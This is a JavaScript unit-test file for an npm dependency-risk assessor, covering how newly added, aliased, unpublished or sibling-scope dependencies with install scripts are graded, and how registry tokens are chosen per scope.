  const unused = (await assessNpm('kindmove', '1.1.0', { oldVersion: '1.0.0', now: NOW, advisories: false })).findings.find(({ id }) => id === 'held-unused-deps')
  assert.deepEqual([unused.severity, unused.dependencies[0].installs?.version], ['critical', '3.0.1'], 'a peer dependency of 1.0.0 moved to its dependencies, installing a 3.0.1 published since with a postinstall')
})

// A patch release out a day, of a package 400 days old, against the version
// before it: `files` and `fields` (its manifest's) what the release holds,
// `was` what the version before held; and `packages` beside it on npm. Many
// download it.
async function patchOf(t, name, { files, fields, was = {}, packages = [], downloads = {}, options = {} }) {
  const index = { 'package.json': '{}', 'index.js': 'module.exports = 1\n' }
  const before = version(name, '1.0.0', { ...index, ...was.files }, { dependencies: {}, scripts: {}, ...was.fields }, ago(400))
  const after = version(name, '1.0.1', { ...index, ...files }, { dependencies: {}, scripts: {}, ...fields }, ago(1))
  const days = Array.from({ length: 72 }, (_, at) => ({ day: new Date(Date.parse('2026-08-01') + at * DAY).toISOString().slice(0, 10), downloads: 4e6 }))
  const asked = npm(t, [{ name, versions: [before, after] }, ...packages], { [name]: { start: '2026-08-01', end: '2026-10-11', downloads: days }, ...downloads })
  return { asked, assessment: await assessNpm(name, '1.0.1', { oldVersion: '1.0.0', now: NOW, advisories: false, ...options }) }
}
// A package of one version, first published `days` ago, `scripts` its install scripts.
const single = (name, number, days, scripts = {}) => ({ name, versions: [version(name, number, { 'package.json': '{}' }, { dependencies: {}, scripts }, ago(days))] })
const tooNew = { id: 'too-new', severity: 'high', published: ago(1) }
// What risk tells of plain-crypto-like 4.2.1, first published two days ago, half a day before the release naming it.
const freshCrypto = { severity: 'critical', tier: null, level: 'is-unpopular', created: ago(1.5), gap: 0.5 * DAY,
  installs: { version: '4.2.1', latest: '4.2.1', published: ago(1.5), scripts: true, new: true } }
const cryptoLike = single('plain-crypto-like', '4.2.1', 1.5, { postinstall: 'node setup.js' })

test('a new dependency the code imports, its package first published since the version compared with: red all the same, as plain-crypto-js to axios 1.14.1 had one require named it', async t => {
  const { assessment } = await patchOf(t, 'requiring', { files: { 'index.js': 'module.exports = require("plain-crypto-like")\n' }, fields: { dependencies: { 'plain-crypto-like': '^4.2.1' } },
    packages: [cryptoLike] })
  assert.deepEqual(assessment.findings, [{ id: 'new-deps', severity: 'critical', dependencies: [{ name: 'plain-crypto-like', kind: null, range: '^4.2.1', ...freshCrypto }] }, tooNew])
  assert.equal(assessment.score.score, 50, 'one red finding')
  assert.deepEqual(assessment.dependencies.added[0].flags, [], 'imported, so not one nothing imports')
  assert.deepEqual(assessment.dependencies.added[0].installs, freshCrypto.installs, 'the version its spec installs told of it too')
})

test('a new dependency only a comment names, its package first published since the version compared with: red, not read as imported and passed over', async t => {
  const { assessment } = await patchOf(t, 'mentioning', { files: { 'index.js': 'module.exports = 1\n// see \'plain-crypto-like\'\n' }, fields: { dependencies: { 'plain-crypto-like': '^4.2.1' } },
    packages: [cryptoLike] })
  assert.deepEqual(assessment.findings, [{ id: 'new-deps', severity: 'critical', dependencies: [{ name: 'plain-crypto-like', kind: null, range: '^4.2.1', ...freshCrypto }] }, tooNew])
})

// npm answers an unpublished package with its times alone, and one it took
// down with a placeholder of its own.
test('a new dependency whose package was unpublished or taken down is told as one npm has for no one, red where it was first published since the version compared with', async t => {
  const unpublished = days => ({ name: 'gone', time: { created: ago(days), modified: ago(0.5), '1.0.0': ago(days), unpublished: { time: ago(0.5), versions: ['1.0.0'] } } })
  const takenDown = days => ({ name: 'gone', 'dist-tags': { latest: '0.0.1-security' }, time: { created: ago(days), modified: ago(0.5), '1.0.0': ago(days), '0.0.1-security': ago(0.5) },
    versions: { '0.0.1-security': { name: 'gone', version: '0.0.1-security', description: 'security holding package', repository: 'npm/security-holder', _npmUser: { name: 'npm' } } } })
  const uncounted = { tier: null, level: 'is-unpopular', missing: true }
  for (const document of [unpublished, takenDown]) {
    const findings = async (days, range) => (await patchOf(t, 'needing', { files: { 'index.js': 'module.exports = require("gone")\n' }, fields: { dependencies: { gone: range } },
      packages: [{ name: 'gone', versions: [], document: document(days) }] })).assessment.findings
    for (const range of ['^1.0.0', '*']) {
      assert.deepEqual(await findings(900, range), [{ id: 'new-deps', severity: 'high', dependencies: [{ name: 'gone', kind: null, range, severity: 'high', ...uncounted }] }, tooNew], `${document.name} ${range}`)
      assert.deepEqual(await findings(1.5, range), [{ id: 'new-deps', severity: 'critical', dependencies: [{ name: 'gone', kind: null, range, severity: 'critical', ...uncounted, created: ago(1.5), gap: 0.5 * DAY }] }, tooNew],
        `${document.name} ${range}, new`)
    }
  }
})

test('a new peer dependency, its package first published since the version compared with: red, as npm and pnpm install a peer all the same', async t => {
  const { assessment } = await patchOf(t, 'peering', { fields: { peerDependencies: { 'plain-crypto-like': '^4.2.1' } }, packages: [cryptoLike] })
  assert.deepEqual(assessment.findings, [{ id: 'new-deps', severity: 'critical', dependencies: [{ name: 'plain-crypto-like', kind: 'peer', range: '^4.2.1', ...freshCrypto }] }, tooNew])
  assert.deepEqual(assessment.dependencies.added[0].flags, [], 'a peer still not held to be imported')
})

test('a dependency the version compared with had, its spec now an alias to a package first published since: red, its earlier spec told', async t => {
  const uses = { 'index.js': 'module.exports = require("crypto-like")\n' }
  const { assessment } = await patchOf(t, 'repointing', { files: uses, fields: { dependencies: { 'crypto-like': 'npm:plain-crypto-like@^4.2.1' } },
    was: { files: uses, fields: { dependencies: { 'crypto-like': '^4.2.0' } } }, packages: [cryptoLike, single('crypto-like', '4.2.0', 2000)] })
  assert.deepEqual(assessment.findings, [{ id: 'new-deps', severity: 'critical',
    dependencies: [{ name: 'crypto-like', kind: null, range: 'npm:plain-crypto-like@^4.2.1', was: '^4.2.0', ...freshCrypto }] }, tooNew])
  assert.deepEqual(assessment.dependencies.changed.map(({ name, from, to, opens }) => [name, from, to, opens]), [['crypto-like', '^4.2.0', 'npm:plain-crypto-like@^4.2.1', 'plain-crypto-like']])
})

test('a new dependency the code imports whose package is old, orange where the version its spec installs runs install scripts and few download it', async t => {
  const days = Array.from({ length: 72 }, (_, at) => ({ day: new Date(Date.parse('2026-08-01') + at * DAY).toISOString().slice(0, 10), downloads: 10 }))
  const { assessment } = await patchOf(t, 'building', { files: { 'index.js': 'module.exports = require("niche-addon")\n' }, fields: { dependencies: { 'niche-addon': '^2.0.0' } },
    packages: [single('niche-addon', '2.0.0', 900, { install: 'node-gyp rebuild' })], downloads: { 'niche-addon': { start: '2026-08-01', end: '2026-10-11', downloads: days } } })
  assert.deepEqual(assessment.findings, [{ id: 'new-deps', severity: 'high', dependencies: [{ name: 'niche-addon', kind: null, range: '^2.0.0', severity: 'high', tier: null, level: 'is-unpopular',
    installs: { version: '2.0.0', latest: '2.0.0', published: ago(900), scripts: true, new: false } }] }, tooNew])
})

test('a new dependency on an old package raises nothing: one many download, and one few do that runs no install scripts', async t => {
  const days = Array.from({ length: 72 }, (_, at) => ({ day: new Date(Date.parse('2026-08-01') + at * DAY).toISOString().slice(0, 10), downloads: 4e6 }))
  const { assessment } = await patchOf(t, 'ordinary', { files: { 'index.js': 'require("well-worn")\nrequire("quiet-helper")\n' },
    fields: { dependencies: { 'well-worn': '^3.0.0', 'quiet-helper': '^1.0.0' }, peerDependencies: { 'well-worn': '>=2' } },
    packages: [single('well-worn', '3.0.0', 2000), single('quiet-helper', '1.0.0', 900)], downloads: { 'well-worn': { start: '2026-08-01', end: '2026-10-11', downloads: days } } })
  assert.deepEqual(assessment.findings, [tooNew])
  assert.equal(assessment.score.score, 0)
  assert.deepEqual(assessment.dependencies.added.map(({ name, kind, level }) => [name, kind, level]), [['quiet-helper', null, 'is-unpopular'], ['well-worn', null, 'is-top'], ['well-worn', 'peer', 'is-top']])
})

test('a new dependency nothing imports is graded as one nothing imports alone, not as a new one too, its peer of the same package neither', async t => {
  const { assessment } = await patchOf(t, 'unusing', { fields: { dependencies: { 'plain-crypto-like': '^4.2.1' }, peerDependencies: { 'plain-crypto-like': '^4.2.1' } }, packages: [cryptoLike] })
  assert.deepEqual(assessment.findings, [{ id: 'held-unused-deps', severity: 'critical', dependencies: [{ name: 'plain-crypto-like', kind: null, range: '^4.2.1', added: true, ...freshCrypto }] }, tooNew])
  assert.equal(assessment.score.score, 50, 'one red finding, its package counted once')
})

test('a new dependency in the scope of the package assessed, first published with the release: orange whether or not anything imports it, as a monorepo adds a sibling', async t => {
  const sibling = single('@fluo-like/diagnostics', '4.0.0', 1.5)
  const told = { severity: 'high', sibling: true, tier: null, level: 'is-unpopular', created: ago(1.5), gap: 0.5 * DAY,
    installs: { version: '4.0.0', latest: '4.0.0', published: ago(1.5), scripts: false, new: true } }
  const fields = { dependencies: { '@fluo-like/diagnostics': '^4.0.0' } }
  const imported = await patchOf(t, '@fluo-like/email', { files: { 'index.js': 'module.exports = require("@fluo-like/diagnostics")\n' }, fields, packages: [sibling] })
  assert.deepEqual(imported.assessment.findings, [{ id: 'new-deps', severity: 'high', dependencies: [{ name: '@fluo-like/diagnostics', kind: null, range: '^4.0.0', ...told }] }, tooNew])
  const unused = await patchOf(t, '@fluo-like/mail', { fields, packages: [sibling] })
  assert.deepEqual(unused.assessment.findings, [{ id: 'held-unused-deps', severity: 'high', dependencies: [{ name: '@fluo-like/diagnostics', kind: null, range: '^4.0.0', added: true, ...told }] }, tooNew],
    'one nothing imports: orange too, not red as another scope\'s would be')
  assert.equal(unused.assessment.score.score, 20)
})

test('a new dependency in the scope of the package assessed that runs install scripts is red as any other, imported or not', async t => {
  const sibling = single('@fluo-like/setup', '4.0.0', 1.5, { postinstall: 'node setup.js' })
  const told = { severity: 'critical', tier: null, level: 'is-unpopular', created: ago(1.5), gap: 0.5 * DAY, installs: { version: '4.0.0', latest: '4.0.0', published: ago(1.5), scripts: true, new: true } }
  const fields = { dependencies: { '@fluo-like/setup': '^4.0.0' } }
  const imported = await patchOf(t, '@fluo-like/email', { files: { 'index.js': 'module.exports = require("@fluo-like/setup")\n' }, fields, packages: [sibling] })
  assert.deepEqual(imported.assessment.findings, [{ id: 'new-deps', severity: 'critical', dependencies: [{ name: '@fluo-like/setup', kind: null, range: '^4.0.0', ...told }] }, tooNew])
  const unused = await patchOf(t, '@fluo-like/mail', { fields, packages: [sibling] })
  assert.deepEqual(unused.assessment.findings, [{ id: 'held-unused-deps', severity: 'critical', dependencies: [{ name: '@fluo-like/setup', kind: null, range: '^4.0.0', added: true, ...told }] }, tooNew],
    'as the @tanstack/setup and @antv/setup packages were to theirs')
})

test('a new platform package in the scope of those the version compared with depended on already, first published with the release: orange, as esbuild adds an `@esbuild/…`', async t => {
  const had = { '@builder-like/linux-x64': '1.0.0' }
  const { assessment } = await patchOf(t, 'builder-like', { files: { 'index.js': 'module.exports = require(`@builder-like/${process.platform}-${process.arch}`)\n' },
    fields: { optionalDependencies: { '@builder-like/linux-x64': '1.0.1', '@builder-like/openharmony-arm64': '1.0.1' } },
    was: { files: { 'index.js': 'module.exports = require(`@builder-like/${process.platform}-${process.arch}`)\n' }, fields: { optionalDependencies: had } },
    packages: [single('@builder-like/openharmony-arm64', '1.0.1', 1.5), { name: '@builder-like/linux-x64',
      versions: [version('@builder-like/linux-x64', '1.0.0', { 'package.json': '{}' }, { dependencies: {}, scripts: {} }, ago(400)),
        version('@builder-like/linux-x64', '1.0.1', { 'package.json': '{}' }, { dependencies: {}, scripts: {} }, ago(1.5))] }] })
  assert.deepEqual(assessment.findings, [{ id: 'new-deps', severity: 'high', dependencies: [{ name: '@builder-like/openharmony-arm64', kind: 'optional', range: '1.0.1', severity: 'high', sibling: true,
    tier: null, level: 'is-unpopular', created: ago(1.5), gap: 0.5 * DAY, installs: { version: '1.0.1', latest: '1.0.1', published: ago(1.5), scripts: false, new: true } }] }, tooNew])
  assert.equal(assessment.score.score, 20, 'one orange finding, not red as another scope\'s would be')
})

test('what npm says of a new dependency\'s package is kept by its spec, the version that installs with it, whether or not anything imports it', async t => {
  const cache = store()
  const { asked } = await patchOf(t, 'keeping', { files: { 'index.js': 'module.exports = require("plain-crypto-like")\n' }, fields: { dependencies: { 'plain-crypto-like': '^4.2.1' } },
    packages: [cryptoLike], options: { cache } })
  assert.deepEqual([...cache.kept.keys()].filter(key => key.startsWith('risk/npm/public ')), ['risk/npm/public plain-crypto-like@^4.2.1'])
  assert.deepEqual(cache.kept.get('risk/npm/public plain-crypto-like@^4.2.1'), { at: NOW, created: ago(1.5), installs: { version: '4.2.1', latest: '4.2.1', published: ago(1.5), scripts: true } })
  assert.equal(asked.filter(url => url === `${REGISTRY}/plain-crypto-like`).length, 1, 'its document asked once')
})

test('the version a dependency\'s spec installs, as npm picks it: a tag it names, else latest where that satisfies it, else the highest, one not deprecated first', async () => {
  const doc = { name: 'lib', 'dist-tags': { latest: '4.0.0', next: '5.0.0-rc.1' }, time: { '3.0.0': ago(900), '3.1.0': ago(30), '3.2.0': ago(10), '4.0.0': ago(400), '5.0.0-rc.1': ago(5) },
    versions: { '3.0.0': { version: '3.0.0' }, '3.1.0': { version: '3.1.0', scripts: { postinstall: 'node x.js' } }, '3.2.0': { version: '3.2.0', deprecated: 'broken' },
      '4.0.0': { version: '4.0.0' }, '5.0.0-rc.1': { version: '5.0.0-rc.1' } } }
  const installs = async spec => (await npmPublicFacts('lib', { now: NOW, packument: () => Promise.resolve(doc) }, spec)).installs
  assert.deepEqual(await installs('^3.0.0'), { version: '3.1.0', latest: '4.0.0', published: ago(30), scripts: true }, 'the highest 3.x not deprecated, latest 4.0.0 not satisfying it')
  assert.deepEqual(await Promise.all(['^4.0.0', '*', '', 'next', 'npm:lib@~3.0.0', 'npm:lib'].map(async spec => (await installs(spec)).version)),
    ['4.0.0', '4.0.0', '4.0.0', '5.0.0-rc.1', '3.0.0', '4.0.0'], 'latest where it satisfies; a tag; an alias by its own range')
  assert.equal((await installs(' NPM:lib@~3.0.0 ')).version, '3.0.0', 'an alias as specs.js npmAlias reads one, its case and spaces aside')
  const hooked = async extra => (await npmPublicFacts('hooked', { now: NOW, packument: () => Promise.resolve({ name: 'hooked', 'dist-tags': { latest: '1.0.0' }, time: { '1.0.0': ago(30) },
    versions: { '1.0.0': { version: '1.0.0', ...extra } } }) }, '^1.0.0')).installs.scripts
  assert.deepEqual(await Promise.all([{}, { gypfile: true }, { hasInstallScript: true }].map(hooked)), [false, true, true], 'node-gyp\'s for a binding.gyp, or as the registry says')
  const deprecatedLatest = { name: 'lib', 'dist-tags': { latest: '2.0.0' }, time: { '1.0.0': ago(90), '2.0.0': ago(30) },
    versions: { '1.0.0': { version: '1.0.0', scripts: { postinstall: 'node x.js' } }, '2.0.0': { version: '2.0.0', deprecated: 'broken' } } }
  assert.equal((await npmPublicFacts('lib', { now: NOW, packument: () => Promise.resolve(deprecatedLatest) }, '*')).installs.version, '1.0.0', 'not a latest deprecated')
  const prereleased = { name: 'lib', 'dist-tags': { latest: '2.0.0-beta.1' }, time: { '2.0.0-beta.1': ago(30) }, versions: { '2.0.0-beta.1': { version: '2.0.0-beta.1' } } }
  assert.deepEqual(await Promise.all(['*', '', 'npm:lib', '^2.0.0'].map(async spec => (await npmPublicFacts('lib', { now: NOW, packument: () => Promise.resolve(prereleased) }, spec)).installs?.version ?? null)),
    ['2.0.0-beta.1', '2.0.0-beta.1', '2.0.0-beta.1', null], 'a prerelease latest for any range, as npm takes it, not for one it doesn\'t satisfy')
  assert.deepEqual(await Promise.all(['^9.0.0', 'github:a/b', 'https://example.com/lib.tgz'].map(installs)), [null, null, null], 'none satisfying it, nor a spec that is no range')
  assert.deepEqual(await npmPublicFacts('lib', { now: NOW, packument: () => Promise.resolve(doc) }), { created: ago(900) }, 'none asked without a spec')
})

test('a new dependency\'s package told by its downloads but its latest two weeks\', and its age where it is new since the version compared with', () => {
  const now = Date.parse('2026-10-12T12:00:00Z')
  const days = (perDay, latest = perDay) => ({ start: '2026-08-01', end: '2026-10-11', days: Array.from({ length: 72 }, (_, i) => i < 58 ? perDay : latest) })
  assert.deepEqual(npmSettledDownloads(days(100, 1e6), now), { start: '2026-08-01', end: '2026-09-27', days: Array.from({ length: 58 }, () => 100) }, 'to the day before its latest two weeks')
  assert.equal(npmAddedDependency({ downloads: days(100, 1e6) }, now).tier, Infinity, 'just pulled in, 1M a day of late: unpopular as it was')
  assert.deepEqual([npmAddedDependency({ downloads: days(4e6) }, now)].map(({ tier, wanted }) => [tier, wanted]), [[2000, false]], 'in the top 20,000: its age not asked')
  // Downloads are cheap to fake: a package registered weeks ahead and downloaded
  // into the top 20,000 since is asked its age all the same, by its quiet start.
  const emerging = { start: '2026-08-01', end: '2026-10-11', days: Array.from({ length: 72 }, (_, i) => i < 30 ? 0 : 4e6) }
  assert.deepEqual([npmAddedDependency({ downloads: emerging }, now)].map(({ tier, wanted }) => [tier, wanted]), [[2000, true]], 'none counted as its window opens: its age asked whatever its tier')
  assert.deepEqual(npmAddedDependency({ downloads: emerging, listed: { created: '2026-08-30T00:00:00.000Z', private: false }, published: ['2026-08-01T00:00:00.000Z', '2026-10-11T00:00:00.000Z'] }, now),
    { tier: 2000, wanted: true, created: '2026-08-30T00:00:00.000Z', gap: 42 * DAY }, 'and new since the version compared with, among the top 20,000 or not')
  assert.equal(npmAddedDependency({ downloads: { ...emerging, days: emerging.days.with(3, 1) } }, now).wanted, false, 'one download in its first week: it was there')
  const axios = ['2026-03-27T19:01:40.000Z', '2026-03-31T00:21:58.000Z']
  assert.deepEqual(npmAddedDependency({ downloads: null, listed: { created: '2026-03-30T05:57:32.867Z', private: false }, published: axios }, now),
    { tier: Infinity, wanted: true, created: '2026-03-30T05:57:32.867Z', gap: 66_265_133 }, 'none counted: unpopular, and new since the version compared with')
  assert.equal(npmAddedDependency({ downloads: null, listed: { created: '2026-03-30T05:57:32.867Z', private: true }, published: axios }, now).tier, null, 'a private one: not told')
  assert.equal(npmAddedDependency({ downloads: days(0), listed: { created: '2020-01-01T00:00:00.000Z', private: false }, published: axios }, now).created, null, 'not one that existed before')
  assert.deepEqual(npmAddedDependency({ downloads: days(4e6), listed: { created: '2026-03-30T05:57:32.867Z', private: false }, published: axios, unused: true }, now),
    { tier: 2000, wanted: true, created: '2026-03-30T05:57:32.867Z', gap: 66_265_133 }, 'one nothing imports: its age asked whatever its tier, as it grades it')
})

test('a version document read for what risk reads of it', () => {
  const [known] = publishers
  assert.deepEqual(npmVersionManifest({ _npmUser: { name: known, email: 'x@example.com' }, deprecated: 'use another', scripts: { prepare: 'tsc', postinstall: 'node x.js' },
    dependencies: { a: '1' }, devDependencies: { b: '1' }, dist: { attestations: { provenance: {} } } }),
  { deprecated: 'use another', publisher: known, knownAccounts: [known], dependencies: { a: '1' }, provenance: true, installScripts: { postinstall: 'node x.js' } })
  assert.deepEqual(npmVersionManifest({ _npmUser: { name: 'GitHub Actions', trustedPublisher: { id: 'github' } } }), { trustedPublisher: 'GitHub Actions' })
  assert.deepEqual(npmVersionManifest({ _npmUser: { name: 'CircleCI', email: 'npm-oidc-no-reply@github.com', trustedPublisher: { id: 'circleci' } } }), { trustedPublisher: 'CircleCI' }, 'named in a word, as an account is')
  assert.deepEqual(npmVersionManifest({ _npmUser: { name: 'alice', email: 'a@example.com', trustedPublisher: { id: 'github' } } }), { publisher: 'alice' })
})

test('risk reads a scoped package with its scope\'s own npm token, else the general ones, and an unscoped one with none', async t => {
  const names = ['ACME_NPM_TOKEN', 'NPM_TOKEN_OTHER', 'PREVENTIVE_MEASURES_NPM_TOKEN', 'STASIS_NPM_TOKEN', 'NPM_TOKEN']
  const before = Object.fromEntries(names.map(name => [name, process.env[name]]))
  t.after(() => { for (const name of names) { if (before[name] === undefined) delete process.env[name]; else process.env[name] = before[name] } })
  Object.assign(process.env, { ACME_NPM_TOKEN: 'acme', NPM_TOKEN_OTHER: 'other', PREVENTIVE_MEASURES_NPM_TOKEN: 'pm', NPM_TOKEN: 'plain' })
  delete process.env.STASIS_NPM_TOKEN
  const asked = new Map()
  t.mock.method(globalThis, 'fetch', (url, init) => {
    asked.set(decodeURIComponent(new URL(url).pathname.slice(1)), new Headers(init?.headers).get('authorization'))
    return Promise.resolve(Response.json({ versions: { '1.0.0': {} }, time: { '1.0.0': '2026-01-01T00:00:00.000Z' } }))
  })
  for (const name of ['@acme/x', '@other/x', '@third/x', 'plain']) await npmPackageReleases(name, {})
  assert.deepEqual(Object.fromEntries(asked), { '@acme/x': 'Bearer acme', '@other/x': 'Bearer other', '@third/x': 'Bearer pm', plain: null })
})
